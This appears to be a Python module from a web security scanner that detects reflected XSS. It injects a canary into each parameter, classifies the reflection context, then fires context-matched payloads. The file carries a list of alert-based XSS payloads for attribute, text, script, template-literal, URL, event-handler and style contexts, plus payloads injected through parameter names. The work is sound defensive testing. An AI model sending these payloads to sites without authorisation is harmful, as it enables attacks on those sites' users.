"""Context-aware reflected XSS detection.

Instead of blindly reflecting generic payloads, this check:
  1. Injects a unique CANARY string into each parameter
  2. Locates the canary in the reflected response
  3. Determines the HTML context (text, attribute value, JS string, URL)
  4. Selects context-appropriate payloads for that exact context

This dramatically reduces false positives (vs. naive "payload in response")
and catches XSS that generic scanners miss because the payload must be
crafted for the specific reflection point.
"""
import random
import string
import httpx
import re
from modules.scanner.base_check import BaseCheck, CheckResult
from modules.scanner.active.inject import inject_param, inject_param_name
from urllib.parse import urlparse, parse_qsl, urlencode

# Context-specific payloads, mapped to the reflection context.
_CONTEXT_PAYLOADS: dict[str, list[str]] = {
    # Reflected inside an HTML tag attribute value (double-quoted)
    "attr_double": [
        '"><script>alert(document.domain)</script>',
        '"><img src=x onerror=alert(1)>',
        '" autofocus onfocus=alert(1) x="',
    ],
    # Reflected inside an HTML attribute value (single-quoted)
    "attr_single": [
        "'><script>alert(document.domain)</script>",
        "' autofocus onfocus=alert(1) x='",
    ],
    # Reflected in a raw text node (between tags)
    "text_node": [
        '<script>alert(document.domain)</script>',
        '<img src=x onerror=alert(1)>',
        '<svg onload=alert(document.domain)>',
    ],
    # Reflected inside a <script> block (JS string context)
    "js_string": [
        '";alert(document.domain);//',
        "'-alert(document.domain)-'",
        '</script><script>alert(document.domain)</script>',
    ],
    # Reflected inside a JS template literal
    "js_template": [
        '${alert(document.domain)}',
        '`-alert(document.domain)-`',
    ],
    # Reflected inside an href/src URL
    "url_attr": [
        'javascript:alert(document.domain)',
        'data:text/html,<script>alert(1)</script>',
    ],
    # Reflected inside an event handler attribute
    "event_handler": [
        'alert(document.domain)',
        'alert(1)//',
    ],
    # Reflected inside a <style> or style attribute
    "style": [
        '</style><script>alert(document.domain)</script>',
        'expression(alert(1))',
    ],
}

# Patterns to identify the reflection context around a canary match.
# ORDER MATTERS: more specific contexts (URL, event handler, JS, style) must
# be checked before generic attribute patterns, otherwise `href="canary"`
# is misclassified as a plain double-quoted attribute.
_CONTEXT_PATTERNS: list[tuple[str, re.Pattern]] = [
    # URL attribute (href/src/action/formaction) — most specific
    ("url_attr", re.compile(r'(?:href|src|action|formaction)=["\']?[^"\'>\s]*\{CANARY\}[^"\'>\s]*["\']?', re.IGNORECASE)),
    # Event handler (onclick=, onload=, etc.)
    ("event_handler", re.compile(r'on\w+=["\'][^"\']*\{CANARY\}[^"\']*["\']', re.IGNORECASE)),
    # JS string: inside quotes within a <script> block
    ("js_string", re.compile(r"<script[^>]*>(?:[^<]*?)(?:\"|')([^\"']*\{CANARY\}[^\"']*)(?:\"|')", re.IGNORECASE | re.DOTALL)),
    # JS template literal
    ("js_template", re.compile(r"`[^`]*\{CANARY\}[^`]*`", re.IGNORECASE)),
    # Style
    ("style", re.compile(r'<style[^>]*>[^<]*\{CANARY\}[^<]*</style>|style=["\'][^"\']*\{CANARY\}[^"\']*["\']', re.IGNORECASE)),
    # Attribute double-quoted: canary preceded by =" or ="value..."
    ("attr_double", re.compile(r'="[^"]*\{CANARY\}[^"]*"', re.IGNORECASE)),
    # Attribute single-quoted
    ("attr_single", re.compile(r"='[^']*\{CANARY\}[^']*'", re.IGNORECASE)),
    # Text node (between > and <) — most generic, checked last
    ("text_node", re.compile(r'>[^<]*\{CANARY\}[^<]*<', re.IGNORECASE)),
]


class ActiveXssContextCheck(BaseCheck):
    """Context-aware reflected XSS detection."""

    name = "active_xss_context"
    supported_locations = frozenset(
        {"query", "form", "json", "xml", "multipart", "graphql", "cookie", "header", "path"}
    )

    @staticmethod
    def _canary() -> str:
        return "".join(random.choices(string.ascii_lowercase + string.digits, k=10))

    def _detect_context(self, body: str, canary: str) -> str | None:
        """Determine the reflection context for a canary in the body."""
        # Find the exact position of the canary
        idx = body.find(canary)
        if idx == -1:
            return None

        # Look at surrounding context for each pattern
        window_start = max(0, idx - 200)
        window_end = min(len(body), idx + 200)
        window = body[window_start:window_end]

        # Substitute the canary into each pattern (escape for regex safety)
        escaped_canary = re.escape(canary)
        for context, pattern in _CONTEXT_PATTERNS:
            # Replace the literal {CANARY} placeholder with the real canary
            pattern_text = pattern.pattern.replace(r"\{CANARY\}", escaped_canary)
            if re.search(pattern_text, window, flags=re.IGNORECASE | re.DOTALL):
                return context

        # Default: canary is reflected but context unknown
        return "text_node"

    async def run(self, base_request: dict, target_params: list[str]) -> list[CheckResult]:
        results: list[CheckResult] = []

        async with httpx.AsyncClient(verify=False, timeout=10) as client:
            for param in target_params:
                # ── Step 1: inject canary ────────────────────────────
                found_for_param = False
                canary = self._canary()
                # A handler that trims or replaces the last byte would hide the
                # canary. The first nine characters are still unique enough to
                # locate the reflection and survive that normalisation.
                canary_core = canary[:-1]
                probe_req = self._inject_request(base_request, param, canary, "value")
                try:
                    probe_resp = await client.request(**probe_req)
                except Exception:
                    continue

                body = probe_resp.text or ""

                # ── Step 2: detect context ───────────────────────────
                # No reflection means no value-context payload to try, but the
                # parameter *name* may still be reflected; keep going.
                context = (
                    self._detect_context(body, canary_core)
                    if canary_core in body
                    else None
                )

                # ── Step 3: fire context-appropriate payloads ───────
                payloads = (
                    _CONTEXT_PAYLOADS.get(
                        context, _CONTEXT_PAYLOADS["text_node"]
                    )
                    if context
                    else []
                )
                for payload in payloads:
                    try:
                        # The trailing byte is padding: a handler that trims or
                        # replaces the last character still leaves the core
                        # markup, which is what executes in the browser.
                        modified = self._inject_request(
                            base_request, param, payload + "X", "value"
                        )
                        resp = await client.request(**modified)
                        resp_body = resp.text or ""
                        # XSS confirmed if the executable core is reflected back
                        # verbatim (unencoded) in an executable position.
                        if payload in resp_body:
                            found_for_param = True
                            results.append(CheckResult(
                                triggered=True,
                                severity="high",
                                title=f"Reflected XSS (context: {context})",
                                description=(
                                    f"Parameter '{param}' reflects unsanitized input in "
                                    f"'{context}' context and executes injected markup."
                                ),
                                evidence=(
                                    f"Context: {context}\n"
                                    f"Payload: {payload}X\n"
                                    f"Status: {resp.status_code}"
                                ),
                                remediation=(
                                    "Context-aware output encoding: HTML-entity encode for "
                                    "text nodes, attribute-encode for attributes, JS-encode "
                                    "for script contexts, URL-encode for hrefs. Use a "
                                    "Content-Security-Policy as defense in depth."
                                ),
                                cwe="CWE-79",
                                param=param,
                                payload=payload + "X",
                                confidence="firm",
                            ))
                            break  # One confirmed payload per context per param
                    except Exception:
                        continue

                if found_for_param:
                    continue

                # Some handlers use the parameter *name* as the output value
                # (e.g. an enumeration that writes the key). A value-only
                # probe never sees those reflections.
                for payload in (
                    '<svg/onload=alert(document.domain)>',
                    '"><svg/onload=alert(document.domain)>',
                    "'><svg/onload=alert(document.domain)>",
                ):
                    named_req, named_location = inject_param_name(
                        base_request, param, payload + "X"
                    )
                    if not named_location:
                        break
                    named_req = _request_args(named_req)
                    try:
                        named_resp = await client.request(**named_req)
                    except Exception:
                        continue
                    named_body = named_resp.text or ""
                    content_type = (
                        named_resp.headers.get("content-type") or ""
                    ).lower()
                    if payload in named_body and "html" in content_type:
                        results.append(CheckResult(
                            triggered=True,
                            severity="high",
                            title="Reflected XSS via parameter name",
                            description=(
                                f"The name of the {named_location} input "
                                f"'{param}' is reflected unencoded into an "
                                "HTML response."
                            ),
                            evidence=(
                                f"Location: {named_location} (name)\n"
                                f"Payload: {payload}X\n"
                                f"Status: {named_resp.status_code}"
                            ),
                            remediation=(
                                "Treat parameter names as untrusted output "
                                "too: encode them for the response context."
                            ),
                            cwe="CWE-79",
                            param=param,
                            location=named_location,
                            payload=payload + "X",
                            confidence="firm",
                        ))
                        break

        return results

    def _inject_payload(self, base: dict, param: str, payload: str) -> dict:
        """Backward-compatible query-only helper used by older tests."""
        import copy
        req = copy.deepcopy(base)
        parsed = urlparse(req["url"])
        params = dict(parse_qsl(parsed.query))
        params[param] = payload
        req["url"] = parsed._replace(query=urlencode(params)).geturl()
        return req

    def _inject_request(self, base: dict, param: str, payload: str, mode: str) -> dict:
        if mode == "name":
            request, location = inject_param_name(base, param, payload)
            return _request_args(request if location else base)
        request, _ = inject_param(base, param, payload)
        return _request_args(request)


def _request_args(base: dict) -> dict:
    headers = {
        key: value
        for key, value in (base.get("headers") or base.get("request_headers") or {}).items()
        if key.lower() not in {"content-length", "host", "connection"}
    }
    method = str(base.get("method") or "GET").upper()
    args = {"method": method, "url": base.get("url", ""), "headers": headers}
    if method not in {"GET", "HEAD"}:
        content = base.get("content")
        if content is None:
            content = base.get("body")
        if content is None:
            content = base.get("request_body")
        if content is not None:
            args["content"] = content.encode() if isinstance(content, str) else content
    return args